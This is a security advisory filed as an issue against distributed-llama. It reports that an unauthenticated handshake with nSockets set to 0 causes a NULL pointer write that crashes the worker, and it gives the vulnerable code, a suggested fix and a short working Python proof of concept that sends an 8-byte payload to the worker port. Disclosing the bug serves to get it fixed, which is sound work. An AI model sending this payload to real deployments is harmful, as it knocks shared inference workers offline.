Title: [Security] Unauthenticated `nSockets=0` handshake crashes worker via NULL pointer dereference in `NnNetwork::serve()`

Body:

## Summary

`NnNetwork::serve()` reads the attacker-controlled `nSockets` field from the
incoming worker-handshake packet and uses it as a `std::vector` size, then
immediately writes to `sockets[0]`. Sending `nSockets = 0` makes the vector
empty, so the write targets the null data pointer and terminates the worker
with SIGSEGV. The worker listens on `0.0.0.0:9990` by default and the handshake
has no authentication.

## Affected code

`src/nn/nn-network.cpp`:

```cpp
// :422 NnNetwork::serve()
readSocket(rootSocketFd, &nSockets, sizeof(nSockets));   // untrusted
NnUint nNodes = nSockets - 1;                            // 0xffffffff when 0
readSocket(rootSocketFd, &nodeIndex, sizeof(nodeIndex));

std::vector<NnSocket> sockets(nSockets);                 // size 0
sockets[0].assign(rootSocket.release());                 // :438 -> NULL
```

`NnSocket::assign()` at `:313` dereferences `this` first in
`assert(this->fd == -1)` and then writes `this->fd = fd` when `NDEBUG` is set.

## Reproduction

Tested on current `main`, commit `2c00f656d988` (2026-12-10), Linux x86-64,
GCC 13.3.

```sh
make -j4 dllama
./dllama worker --port 9990 &
python3 - <<'PY'
import socket, struct
s = socket.create_connection(("127.0.0.1", 9990), timeout=3)
s.sendall(struct.pack("<II", 0, 0))   # nSockets = 0, nodeIndex = 0
s.close()
PY
# worker exits with SIGSEGV (exit status -11)
```

ASan build (`make clean && make DEBUG=1 -j4 dllama`) aborts with:

```
ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000
    #0 NnSocket::assign(int) src/nn/nn-network.cpp:314
    #1 NnNetwork::serve(char const*, int) src/nn/nn-network.cpp:438
    #2 runWorkerApp(AppCliArgs*) src/app.cpp:342
```

Full logs and the PoC script are at
`https://github.com/xy-su17/xinyusu-security-advisories/tree/main/35_distributed_llama_nsockets_null_write`.

## Impact

Any host that can reach the worker port can crash the worker with one 8-byte
TCP payload. In a multi-node deployment the root node cannot progress until
the worker is restarted, so all inference requests sharing that worker are
disrupted. CVSS v3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = 7.5 (High).

## Note on prior work

PR #295 hardened the worker protocol's wire strings (`readString` and the
weight `opName`) against unbounded lengths and missing NUL terminators. That
change is already in the tested tree and does not validate `nSockets`,
`nodeIndex`, or the `sockets[0]` index, so this is a separate defect.

## Suggested fix

Validate the handshake before constructing/indexing the socket array:

```cpp
if (nSockets < 2 || nodeIndex >= nSockets - 1)
    throw NnConnectionSocketException("invalid worker handshake");
```

Also bound `hostLen` before `new char[hostLen]` and require the terminating NUL.
